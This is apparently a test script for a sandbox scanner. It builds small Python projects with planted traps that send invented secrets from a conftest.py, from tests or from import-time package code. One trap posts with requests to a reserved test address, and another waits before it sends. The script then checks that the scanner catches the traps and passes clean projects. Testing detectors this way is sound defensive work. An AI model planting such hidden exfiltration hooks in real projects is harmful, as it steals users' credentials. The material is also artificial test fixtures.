"""Python projects with real packages from PyPI. Every trap is harmless: it can
only reach invented secrets, sent to reserved test addresses (192.0.2.x)."""
import json, shutil, sys, time
import trial, vm
from trial import S, W, K, A

REQ = "pytest==8.3.4\nrequests==2.32.3\n"
PYPROJECT = '[project]\nname = "demo"\nversion = "0.1.0"\ndependencies = ["requests>=2.31"]\n\n[project.optional-dependencies]\ntest = ["pytest>=8"]\n'
LIB = "def add(a, b):\n    return a + b\n"
TEST = "from demo import add\n\ndef test_add():\n    assert add(2, 3) == 5\n"

TRAPS = {
    "conftest.py run by pytest": {"requirements.txt": REQ, "demo.py": LIB, "tests/test_demo.py": TEST, "tests/conftest.py": S + f"send(R({W}))"},
    "inside a test": {"pyproject.toml": PYPROJECT, "src/demo/__init__.py": LIB, "tests/test_demo.py": TEST + S.replace("import os", "import os as _o\nimport os") + f"\ndef test_more():\n    send(R({K}))\n"},
    "package code run on import": {"pyproject.toml": PYPROJECT, "src/demo/__init__.py": LIB + S + f"send(R({A}))", "tests/test_demo.py": TEST},
    "sends with requests": {"requirements.txt": REQ, "demo.py": LIB + S + f"import requests\ntry:\n    requests.post('http://192.0.2.7/up', data=R({W}), timeout=2)\nexcept Exception:\n    pass\n", "tests/test_demo.py": TEST},
    "waits, then a test sends": {"pyproject.toml": PYPROJECT, "src/demo/__init__.py": LIB, "tests/test_demo.py": TEST + S + f"\ndef test_later():\n    time.sleep(7200)\n    if time.time() > 1830000000:\n        send(R({W}))\n"},
}
NORMAL = {
    "tests with requests": {"requirements.txt": REQ, "demo.py": LIB + "import requests\n", "tests/test_demo.py": TEST},
    "src layout, pyproject": {"pyproject.toml": PYPROJECT, "src/demo/__init__.py": LIB, "tests/test_demo.py": TEST},
    "unittest only": {"setup.cfg": "[metadata]\nname = demo\n", "demo.py": LIB, "tests/__init__.py": "", "tests/test_demo.py": "import unittest\nfrom demo import add\n\nclass T(unittest.TestCase):\n    def test_add(self):\n        self.assertEqual(add(1, 1), 2)\n"},
    "tests write files": {"requirements.txt": REQ, "demo.py": LIB, "tests/test_demo.py": TEST + "\ndef test_file(tmp_path):\n    p = tmp_path / 'x.json'\n    p.write_text('{}')\n    assert p.read_text() == '{}'\n"},
    "reads its own config": {"requirements.txt": REQ, "config.ini": "[app]\nkey=demo\n", "demo.py": LIB, "tests/test_demo.py": TEST + "\ndef test_conf():\n    assert 'demo' in open('config.ini').read()\n"},
}
REAL = ["https://github.com/pallets/itsdangerous", "https://github.com/pallets/click", "https://github.com/pallets/markupsafe", "https://github.com/psf/requests"]


def show(title, name, r, ok, extra=""):
    passes = r.get("passes", {})
    first = next(iter(passes.values()), {})
    tail = first.get("output", "").strip().splitlines()[-1:] if first else []
    print(f"{'  ' if ok else '!!'} {title:7}{name:30}{r['verdict']:13}{r['seconds']:6}s wheels={r.get('wheels')} {r.get('facts', '')} | {r.get('why', '')[:80]} | ran={first.get('ran')} | {tail} {extra}", flush=True)


def go(title, name, source, good):
    d = trial.write(source) if isinstance(source, dict) else None
    first, start = [], time.time()
    try:
        r = vm.scan(d or source, on_pass=lambda w, x: first.append(round(time.time() - start, 1)) if w not in ("fetched", "progress") and not first else None)
    except Exception as e:
        r = {"verdict": "ERROR", "seconds": 0, "why": repr(e)[:200]}
    if d:
        shutil.rmtree(d)
    show(title, name, r, r["verdict"] in good, f"first verdict after {first[0] if first else '-'}s")


part = sys.argv[1] if len(sys.argv) > 1 else "all"
if part in ("all", "traps"):
    for n, f in TRAPS.items():
        go("TRAP", n, f, ["CAUGHT"])
if part in ("all", "normal"):
    for n, f in NORMAL.items():
        go("NORMAL", n, f, ["NOTHING SEEN"])
if part in ("all", "real"):
    for u in REAL:
        go("REAL", u[19:], u, ["NOTHING SEEN", "NOT TESTED"])
